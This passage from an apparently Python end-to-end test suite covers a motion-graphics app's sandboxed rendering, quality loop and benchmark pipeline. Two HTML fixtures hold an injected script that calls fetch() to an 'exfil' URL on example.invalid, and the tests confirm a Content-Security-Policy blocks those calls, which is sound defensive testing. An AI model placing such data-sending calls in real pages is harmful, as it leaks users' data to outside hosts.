                        richEvents: rich.frames.map(f => f.event),
                        richScenes: rich.sampledScenes,
                        richBlank: rich.blankFrames,
                        richMaxW: Math.max(...rich.frames.map(f => f.width)),
                        blankStatus: blank.status,
                        blankFrames: blank.blankFrames,
                        blankCount: blank.frames.length,
                        remainingIframes: document.querySelectorAll('iframe').length,
                      };
                    }""",
                    {"richHtml": HYBRID_HTML_MULTI_SVG, "blankHtml": blank_html, "spec": q2_spec},
                )
                ok_ev = (
                    ev_res["richStatus"] == "succeeded"
                    and 2 <= ev_res["richCount"] <= 8
                    and ev_res["richEvents"][0] == "opening"
                    and ev_res["richEvents"][-1] == "ending"
                    and ev_res["richMaxW"] <= 768
                    and ev_res["richBlank"] == 0
                    and ev_res["blankStatus"] == "succeeded"
                    and ev_res["blankFrames"] == ev_res["blankCount"]
                    and ev_res["remainingIframes"] == 0
                )
                record("q2-event-aware-sampling-and-blank-detection", ok_ev, f"{ev_res}")

                # 14. Q2 Security Boundary: Unauthorized External Fetch Blocked by Strict CSP (0 External Requests)
                external_requests = []

                def _track_ext(req):
                    if not req.url.startswith(f"http://127.0.0.1:{frontend_port}") and not req.url.startswith("data:") and not req.url.startswith("blob:"):
                        external_requests.append(req.url)

                page.on("request", _track_ext)
                malicious_html = """<!doctype html><html><head>
                <meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'unsafe-inline'; img-src 'self' data: blob:; connect-src 'none';">
                <script src="/motion/gsap.min.js"></script><script src="/motion/canvloom-runtime.js"></script>
                <style>html,body{margin:0;width:100%;height:100%;background:#111;color:#fff;}</style>
                </head><body><div id="box">SAFE</div><script>
                try { fetch('https://example.invalid/exfil?secret=1').catch(()=>{}); } catch(e) {}
                const tl=gsap.timeline({paused:true});tl.to('#box',{x:20,duration:2});window.CanvloomMotion.registerTimeline(tl,2);
                </script></body></html>"""
                sec_res = page.evaluate(
                    """async ({html}) => {
                      const {captureEventAwareKeyframes} = await import('/src/features/motion/motionExporter.ts');
                      const cap = await captureEventAwareKeyframes({
                        html, durationSec: 2, aspectRatio: '16:9', mode: 'standard'
                      });
                      return { status: cap.status, count: cap.frames.length, remainingIframes: document.querySelectorAll('iframe').length };
                    }""",
                    {"html": malicious_html},
                )
                page.remove_listener("request", _track_ext)
                ok_sec = (
                    sec_res["status"] == "succeeded"
                    and sec_res["count"] >= 2
                    and sec_res["remainingIframes"] == 0
                    and len(external_requests) == 0
                )
                record("q2-csp-blocks-external-network", ok_sec, f"{sec_res} external_requests={external_requests}")

                # 15. Q2 Production QualityLoop API E2E (browser capture -> /runs/audit -> /critique no-vision -> /finalize)
                # Exercises the real Go backend + real Chromium captureEventAwareKeyframes with zero paid calls.
                ql_e2e = page.evaluate(
                    """async ({html}) => {
                      // Register a local dummy non-vision model so routing resolves cleanly without external calls.
                      const provResp = await fetch('/api/v1/providers', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({
                          name: 'Offline Q2 Test Provider',
                          baseUrl: 'http://127.0.0.1:1',
                          apiKey: 'sk-offline-test',
                          channels: [{ protocolType: 'openai.chat', baseUrlMode: 'root' }],
                        }),
                      });
                      const prov = await provResp.json();
                      await fetch('/api/v1/models', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({
                          providerId: prov.id,
                          channelId: prov.channels[0].id,
                          providerModelId: 'deepseek-chat',
                          displayName: 'DeepSeek Offline',
                          modality: 'text',
                        }),
                      });

                      const {createManualAuditRunApi, finalizeMotionRunApi} = await import('/src/api/client.ts');
                      const {runMotionQualityLoop} = await import('/src/features/motion/qualityLoop.ts');

                      const audit = await createManualAuditRunApi({
                        currentHtml: html,
                        prompt: 'Offline E2E audit',
                        durationSec: 2,
                        aspectRatio: '16:9',
                        language: 'en',
                        mode: 'standard',
                        routeMode: 'manual',
                        providerId: prov.id,
                        channelId: prov.channels[0].id,
                        model: 'deepseek-chat',
                      });

                      const finalRes = await runMotionQualityLoop({
                        runId: audit.runId,
                        initialRevisionId: audit.revisionId,
                        initialHtml: html,
                        initialHtmlSha256: audit.htmlSha256,
                        durationSec: 2,
                        aspectRatio: '16:9',
                        samplingPlan: audit.samplingPlan,
                        mode: 'standard',
                        maxRepairRounds: audit.qualityLoop.maxRepairRounds,
                        locale: 'en',
                        critiqueRoute: {
                          routeMode: 'manual',
                          providerId: prov.id,
                          channelId: prov.channels[0].id,
                          model: 'deepseek-chat',
                        },
                      });

                      // Also verify accept_draft on a second audit run.
                      const audit2 = await createManualAuditRunApi({
                        currentHtml: html,
                        durationSec: 2,
                        aspectRatio: '16:9',
                        mode: 'standard',
                        routeMode: 'manual',
                        providerId: prov.id,
                        channelId: prov.channels[0].id,
                        model: 'deepseek-chat',
                      });
                      const accepted = await finalizeMotionRunApi(audit2.runId, 'accept_draft');

                      return {
                        auditSource: audit.source,
                        finalStatus: finalRes.status,
                        evalStatus: finalRes.critique?.evaluationStatus,
                        acceptedStatus: accepted.status,
                        acceptedReason: accepted.stopReason,
                        remainingIframes: document.querySelectorAll('iframe').length,
                      };
                    }""",
                    {"html": HYBRID_HTML_MULTI_SVG},
                )
                ok_ql_e2e = (
                    ql_e2e["auditSource"] == "manual_audit"
                    and ql_e2e["finalStatus"] == "degraded"
                    and ql_e2e["evalStatus"] == "not_evaluated"
                    and ql_e2e["acceptedStatus"] == "degraded"
                    and ql_e2e["remainingIframes"] == 0
                )
                record("q2-production-audit-api-no-vision-and-accept-draft", ok_ql_e2e, f"{ql_e2e}")

                # 16. Q2 Single Authoritative Stop Intent (accept_draft never races with auto-cancel)
                stop_race_res = page.evaluate(
                    """async ({html}) => {
                      const provs = await (await fetch('/api/v1/providers')).json();
                      const prov = provs.providers.find(p => p.name === 'Offline Q2 Test Provider');
                      const {createManualAuditRunApi, finalizeMotionRunApi} = await import('/src/api/client.ts');
                      const {runMotionQualityLoop} = await import('/src/features/motion/qualityLoop.ts');

                      const audit = await createManualAuditRunApi({
                        currentHtml: html,
                        durationSec: 2,
                        aspectRatio: '16:9',
                        mode: 'standard',
                        routeMode: 'manual',
                        providerId: prov.id,
                        channelId: prov.channels[0].id,
                        model: 'deepseek-chat',
                      });

                      const ctrl = new AbortController();
                      let stopIntent = null;
                      const loopPromise = runMotionQualityLoop({
                        runId: audit.runId,
                        initialRevisionId: audit.revisionId,
                        initialHtml: html,
                        initialHtmlSha256: audit.htmlSha256,
                        durationSec: 2,
                        aspectRatio: '16:9',
                        samplingPlan: audit.samplingPlan,
                        mode: 'standard',
                        maxRepairRounds: 1,
                        locale: 'en',
                        signal: ctrl.signal,
                        getStopIntent: () => stopIntent,
                        onProgress: (p) => {
                          if (p.phase === 'capturing' && !stopIntent) {
                            stopIntent = 'accept_draft';
                            ctrl.abort();
                          }
                        },
                      });

                      const loopResult = await loopPromise;
                      const accepted = await finalizeMotionRunApi(audit.runId, 'accept_draft');
                      const dupCancel = await finalizeMotionRunApi(audit.runId, 'cancel');

                      return {
                        loopReturnedNullOnCallerStop: loopResult === null,
                        acceptedStatus: accepted.status,
                        acceptedQLStatus: accepted.qualityLoopStatus,
                        dupCancelQLStatus: dupCancel.qualityLoopStatus,
                        remainingIframes: document.querySelectorAll('iframe').length,
                      };
                    }""",
                    {"html": HYBRID_HTML_MULTI_SVG},
                )
                ok_stop_race = (
                    stop_race_res["loopReturnedNullOnCallerStop"] is True
                    and stop_race_res["acceptedStatus"] == "degraded"
                    and stop_race_res["acceptedQLStatus"] == "user_accepted_draft"
                    and stop_race_res["dupCancelQLStatus"] == "user_accepted_draft"
                    and stop_race_res["remainingIframes"] == 0
                )
                record("q2-accept-draft-no-cancel-race", ok_stop_race, f"{stop_race_res}")

                # Scenario 17: Q4 static Styleframe isolated render matrix (SVG, HTML/CSS, Canvas 2D,
                # Hybrid HTML+SVG+inline image, solid/blank rejection, malicious fetch CSP block).
                sf_matrix_ext_reqs = []
                def _on_sf_req(req):
                    url = req.url
                    if not url.startswith("http://127.0.0.1") and not url.startswith("http://localhost") and not url.startswith("data:") and not url.startswith("blob:") and not url.startswith("about:"):
                        sf_matrix_ext_reqs.append(url)
                page.on("request", _on_sf_req)
                sf_matrix_res = page.evaluate(
                    """async () => {
                      const { renderStyleframeInSandbox } = await import('/src/features/motion/motionExporter.ts');
                      const samples = {
                        svgSubject: `<!doctype html><html><body style="margin:0;background:#F4F2EB"><svg viewBox="0 0 960 540" width="960" height="540"><rect x="120" y="100" width="380" height="320" rx="18" fill="#182A34"/><circle cx="310" cy="260" r="90" fill="#006B65"/><text x="560" y="220" font-size="36" fill="#182A34">Optical Module</text></svg></body></html>`,
                        htmlLayout: `<!doctype html><html><body style="margin:0;background:#0F172A;color:#F8FAFC;font-family:sans-serif;display:flex;align-items:center;justify-content:space-between;padding:64px;box-sizing:border-box;width:960px;height:540px"><div style="width:45%;height:260px;background:linear-gradient(135deg,#0EA5E9,#6366F1);border-radius:20px"></div><div style="width:45%"><h1 style="font-size:42px;margin:0">Editorial Grid</h1><p style="font-size:20px;color:#CBD5E1">Structured visual hierarchy</p></div></body></html>`,
                        canvas2d: `<!doctype html><html><body style="margin:0;background:#111827"><canvas id="c" width="960" height="540"></canvas><script>const ctx=document.getElementById('c').getContext('2d');ctx.fillStyle='#111827';ctx.fillRect(0,0,960,540);ctx.fillStyle='#F59E0B';ctx.fillRect(140,120,300,300);ctx.fillStyle='#10B981';ctx.beginPath();ctx.arc(680,270,120,0,Math.PI*2);ctx.fill();</script></body></html>`,
                        hybridInline: `<!doctype html><html><body style="margin:0;background:#FAF8F5;position:relative;width:960px;height:540px;font-family:sans-serif"><svg viewBox="0 0 960 540" style="position:absolute;inset:0;width:100%;height:100%"><rect x="80" y="90" width="400" height="360" fill="#1E293B"/></svg><div style="position:absolute;right:80px;top:160px;color:#0F172A"><h2 style="font-size:34px;margin:0">Hybrid SVG+HTML</h2><img width="64" height="64" src="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHdpZHRoPSI2NCIgaGVpZ2h0PSI2NCI+PHJlY3Qgd2lkdGg9IjY0IiBoZWlnaHQ9IjY0IiBmaWxsPSIjZGY1NTMzIi8+PC9zdmc+" /></div></body></html>`,
                        solidBlank: `<!doctype html><html><body style="margin:0;width:960px;height:540px;background:#F4F2EB"></body></html>`,
                        maliciousCsp: `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; connect-src 'none'"/></head><body style="margin:0;background:#111"><svg viewBox="0 0 960 540"><rect x="100" y="100" width="400" height="300" fill="#22C55E"/></svg><script>try{fetch('https://example.invalid/q4-exfil').catch(()=>{});}catch(e){}</script></body></html>`,
                      };
                      const out = {};
                      for (const [k, html] of Object.entries(samples)) {
                        const r = await renderStyleframeInSandbox({ html, width: 640, height: 360 });
                        out[k] = {
                          renderStatus: r.renderStatus,
                          clientIsBlank: r.clientIsBlank,
                          hasDataUrl: Boolean(r.dataUrl && r.dataUrl.startsWith('data:image/jpeg;base64,')),
                          dataLen: r.dataUrl ? r.dataUrl.length : 0,
                        };
                      }
                      out.remainingIframes = document.querySelectorAll('iframe').length;
                      return out;
                    }"""
                )
                page.remove_listener("request", _on_sf_req)
                ok_sf_matrix = (
                    sf_matrix_res["svgSubject"]["renderStatus"] == "rendered"
                    and sf_matrix_res["svgSubject"]["hasDataUrl"]
                    and sf_matrix_res["htmlLayout"]["renderStatus"] == "rendered"
                    and sf_matrix_res["canvas2d"]["renderStatus"] == "rendered"
                    and sf_matrix_res["hybridInline"]["renderStatus"] == "rendered"
                    and sf_matrix_res["solidBlank"]["renderStatus"] == "blank_rejected"
                    and sf_matrix_res["solidBlank"]["clientIsBlank"] is True
                    and sf_matrix_res["maliciousCsp"]["renderStatus"] == "rendered"
                    and len(sf_matrix_ext_reqs) == 0
                    and sf_matrix_res["remainingIframes"] == 0
                )
                record("q4-styleframe-isolated-render-matrix", ok_sf_matrix, f"ext={sf_matrix_ext_reqs} res={sf_matrix_res}")

                # Scenario 18: Q4 opt-in toggle defaults OFF (and hidden inside collapsed Advanced Settings) in Motion Studio UI.
                motion_tab = page.locator('button:has-text("动效"), button:has-text("Motion")').first
                if motion_tab.count() > 0:
                    motion_tab.click()
                    adv_toggle = page.locator('[data-testid="motion-advanced-settings-toggle"]')
                    adv_toggle.wait_for(state="visible", timeout=5000)
                    adv_toggle.click()
                    page.wait_for_selector('[data-testid="q4-creative-design-toggle"]', timeout=5000)
                toggle_checked = page.evaluate(
                    """() => {
                      const el = document.querySelector('[data-testid="q4-creative-design-toggle"]');
                      return el ? el.checked : null;
                    }"""
                )
                ok_q4_ui = toggle_checked is False
                record("q4-ui-opt-in-default-off", ok_q4_ui, f"toggle_checked={toggle_checked}")

                # Scenario 19: Full Q4 Benchmark End-to-End with Mock OpenAI SSE + Real Go API + Real Chromium + FFmpeg
                import http.server
                import threading
                import urllib.request

                mock_call_count = {"n": 0}
                q4_fused = json.dumps({
                    "creativeBrief": {
                        "schemaVersion": "1.0",
                        "candidateId": "concept-a",
                        "objective": "Explain optical hardware cutaway",
                        "targetAudience": "tech viewers",
                        "coreConcept": "Isometric layered cutaway",
                        "visualMetaphor": "precision technical blueprint",
                        "subjects": [{"name": "Optical Module", "structure": "4-layer isometric body", "keyParts": ["shell", "lens", "chip", "battery"], "appearanceAnchor": "warm paper + deep slate"}],
                        "artDirection": {
                            "visualGoal": "clean technical illustration",
                            "palette": [{"role": "background", "hex": "#F4F2EB"}, {"role": "primary", "hex": "#182A34"}, {"role": "accent", "hex": "#006B65"}],
                            "typography": {"primaryStyle": "sans", "scaleHierarchy": "title > label", "contrastRule": ">=4.5:1"},
                            "materials": "matte paper",
                        },
                        "composition": {"safeMarginPercent": 7, "focalZone": "center-left", "textAndLabelZones": "right track", "hierarchy": ["subject", "title", "labels"]},
                        "narrativeArc": {"opening": "establish", "development": "explode", "climax": "signal", "ending": "lockup"},
                        "cameraAndRhythm": "smooth push",
                        "keyFramesSpec": [{"sceneId": "s02", "targetTimeSec": 3.5, "purpose": "hero cutaway", "verifyFocus": "no overlap", "priority": 1}],
                        "assetPlan": {"items": [{"id": "a1", "name": "Isometric SVG", "category": "procedural_supported", "role": "hero_subject", "sceneIds": ["s01", "s02"], "necessity": "required", "recommendedEngine": "gsap-svg", "feasibility": "supported", "fallbackStrategy": "SVG"}]},
                        "avoid": ["text overlap"],
                    },
                    "spec": {
                        "schemaVersion": "1.0",
                        "title": "Optical Hardware Cutaway",
                        "intent": {"type": "product-explainer", "objective": "Explain optical hardware"},
                        "canvas": {"width": 1920, "height": 1080, "fps": 60, "duration": 8},
                        "seed": 2026,
                        "artDirection": {"concept": "Isometric cutaway", "palette": ["#F4F2EB", "#182A34", "#006B65"], "typography": "sans", "composition": "left subject right labels", "motionLanguage": "mechanical"},
                        "scenes": [
                            {"id": "s01", "start": 0, "end": 2, "purpose": "hook", "visual": "establish", "engine": "gsap-svg", "primitives": ["maskReveal"]},
                            {"id": "s02", "start": 2, "end": 6, "purpose": "breakdown", "visual": "exploded layers", "engine": "gsap-svg", "primitives": ["explodeLayers"]},
                            {"id": "s03", "start": 6, "end": 8, "purpose": "lockup", "visual": "reassemble", "engine": "gsap-svg", "primitives": ["cameraPush"]},
                        ],
                    },
                }, ensure_ascii=False)
                q4_sf_html = '<!doctype html><html><body style="margin:0;background:#F4F2EB"><svg viewBox="0 0 960 540" width="960" height="540"><rect x="120" y="100" width="380" height="320" rx="16" fill="#182A34"/><circle cx="310" cy="260" r="85" fill="#006B65"/><text x="580" y="230" font-size="34" fill="#182A34">Optical Lens</text></svg></body></html>'
                q4_sf_crit = json.dumps({
                    "passed": True, "summary": "Clean isometric composition.",
                    "dimensions": {"subjectAccuracy": 88, "composition": 90, "typography": 86, "colorAndMaterial": 85, "hierarchy": 88, "promptAdherence": 92, "feasibility": 90},
                    "defects": [], "extractedLayoutNotes": ["Subject left x=120..500", "Labels right x=580"],
                })
                q4_final_html = '<!doctype html><html><body style="margin:0;background:#F4F2EB"><svg viewBox="0 0 1920 1080" width="1920" height="1080"><rect id="r" x="240" y="200" width="760" height="640" rx="32" fill="#182A34"/><circle id="c" cx="620" cy="520" r="170" fill="#006B65"/><text x="1160" y="460" font-size="68" fill="#182A34">Optical Lens</text></svg><script>(function(){const DURATION=8;const tl=gsap.timeline({paused:true});tl.to("#r",{y:-60,duration:3},0.5).to("#c",{scale:1.15,transformOrigin:"center",duration:3},2.0).to("#r",{y:0,duration:2},5.5);window.CanvloomMotion.registerTimeline(tl,DURATION);})();</script></body></html>'
                q4_final_crit = json.dumps({
                    "scoreScale": "0-100", "passed": True, "summary": "Consistent with Styleframe.",
                    "dimensions": {"visualBeauty": 87, "creativity": 85, "motion": 86, "visualDetail": 85, "rhythm": 84, "intent": 90, "consistency": 88},
                    "defects": [], "reviewLimitations": ["static frames"],
                })

                class _Q4MockHandler(http.server.BaseHTTPRequestHandler):
                    def log_message(self, format, *args):
                        return
                    def do_POST(self):
                        length = int(self.headers.get("Content-Length", "0"))
                        _ = self.rfile.read(length)
                        mock_call_count["n"] += 1
                        idx = mock_call_count["n"]
                        text = [q4_fused, q4_sf_html, q4_sf_crit, q4_final_html, q4_final_crit][min(idx - 1, 4)]
                        chunk = json.dumps({
                            "id": f"chatcmpl-q4-e2e-{idx}",
                            "model": "gpt-6.2-sol",
                            "choices": [{"index": 0, "delta": {"role": "assistant", "content": text}, "finish_reason": "stop"}],
                            "usage": {"prompt_tokens": 500, "completion_tokens": 400, "total_tokens": 900},
                        })
                        body = f"data: {chunk}\n\ndata: [DONE]\n\n".encode("utf-8")
                        self.send_response(200)
                        self.send_header("Content-Type", "text/event-stream")
                        self.send_header("Content-Length", str(len(body)))
                        self.end_headers()
                        self.wfile.write(body)

                mock_srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Q4MockHandler)
                mock_port = mock_srv.server_address[1]
                mock_thread = threading.Thread(target=mock_srv.serve_forever, daemon=True)
                mock_thread.start()
                try:
                    # Register mock provider against real Go backend
                    prov_req = urllib.request.Request(
                        f"http://127.0.0.1:{backend_port}/api/v1/providers",
                        data=json.dumps({
                            "name": "Q4 Bench Mock",
                            "baseUrl": f"http://127.0.0.1:{mock_port}",
                            "apiKey": "sk-mock-q4-e2e",
                            "channels": [{"protocolType": "openai.chat", "baseUrlMode": "root", "extraConfig": {"allowPrivateNetwork": True}}],
                        }).encode("utf-8"),
                        headers={"Content-Type": "application/json"},
                        method="POST",
                    )
                    with urllib.request.urlopen(prov_req, timeout=10) as pr:
                        prov_data = json.loads(pr.read().decode("utf-8"))
                    with tempfile.TemporaryDirectory(prefix="canvloom-q4-bench-") as q4_tmp:
                        q4_bench_out = Path(q4_tmp) / "q4-bench-e2e"
                        bench_cmd = [
                            sys.executable,
                            str(ROOT / "scripts" / "motion_q0_benchmark.py"),
                            "live",
                            "--out", str(q4_bench_out),
                            "--origin", f"http://127.0.0.1:{frontend_port}",
                            "--api-base", f"http://127.0.0.1:{backend_port}",
                            "--provider", prov_data["id"],
                            "--channel", prov_data["channels"][0]["id"],
                            "--approved-budget-usd", "5.0",
                            "--mode", "standard",
                            "--quality-loop",
                            "--enable-creative-design",
                            "--sample-ids", "B01-01",
                            "--allow-runtime-drift",
                        ]
                        bench_proc = subprocess.run(bench_cmd, cwd=ROOT, capture_output=True, text=True, timeout=180)
                        bench_report_path = q4_bench_out / "report.json"
                        bench_rep = json.loads(bench_report_path.read_text(encoding="utf-8")) if bench_report_path.exists() else {}
                        s0 = (bench_rep.get("samples") or [{}])[0]
                        q4d = s0.get("q4Design") or {}
                        sf0 = (q4d.get("styleframes") or [{}])[0]
                        ql0 = s0.get("qualityLoop") or {}
                        ok_q4_bench = (
                            bench_proc.returncode == 0
                            and (bench_rep.get("summary") or {}).get("movies") == 1
                            and (s0.get("render") or {}).get("status") == "succeeded"
                            and bool(((s0.get("render") or {}).get("video") or {}).get("sha256"))
                            and bool(q4d.get("artDirectionHash"))
                            and q4d.get("styleframeImagesAttached") == 1
                            and sf0.get("renderStatus") == "rendered"
                            and sf0.get("reviewStatus") == "passed"
                            and bool((sf0.get("image") or {}).get("sha256"))
                            and ql0.get("status") == "succeeded"
                            and ql0.get("qualityLoopStatus") == "passed"
                            and mock_call_count["n"] == 5
                        )
                        fail_detail = (s0.get("http") or {}).get("failureReason") or (s0.get("render") or {}).get("failureReason") or (s0.get("generation") or {}).get("errorSummary")
                        record(
                            "q4-benchmark-full-pipeline-e2e",
                            ok_q4_bench,
                            f"rc={bench_proc.returncode} calls={mock_call_count['n']} summary={bench_rep.get('summary')} sf={sf0.get('renderStatus')}/{sf0.get('reviewStatus')} attached={q4d.get('styleframeImagesAttached')} ql={ql0.get('status')}/{ql0.get('qualityLoopStatus')} fail={fail_detail} stderr={bench_proc.stderr.strip()[-200:] if bench_proc.stderr else ''}",
                        )
                finally:
                    mock_srv.shutdown()
                    mock_srv.server_close()

                page.close()
                browser.close()
        finally:
            stop_process(frontend)
            stop_process(backend)
            backend_log.close()
            frontend_log.close()

    return results


def main() -> int:
    out_dir = Path(sys.argv[1]) if len(sys.argv) > 1 else None
    results = run_all_checks(out_dir)
    failed = [name for name, ok, _ in results if not ok]
    print(f"\nSummary: {len(results) - len(failed)}/{len(results)} passed")
    if failed:
        print(f"Failed scenarios: {failed}")
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
